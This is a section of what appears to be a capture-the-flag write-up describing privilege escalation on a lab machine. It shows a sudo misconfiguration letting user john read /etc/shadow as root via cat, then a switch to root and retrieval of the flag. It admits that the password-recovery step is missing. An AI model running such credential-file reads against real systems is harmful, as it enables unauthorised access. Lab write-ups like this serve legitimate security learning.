# 05 — Privilege escalation

The displayed sudo permissions allowed `john` to run `/bin/cat` as root without a password. I used this permission to inspect the root entry in `/etc/shadow`:

```bash
sudo cat /etc/shadow | grep root
```

![Sudo permissions and shadow file](../screenshots/image-17.png)

The final screenshot shows a successful `su root` and access to the root flag:

```bash
su root
whoami
cd /root
cat root.txt
```

![Root session](../screenshots/image-1.png)

The screenshots do not show how the root password was recovered. Add that missing step if you have your original notes.

[Back to the main write-up](../README.md)
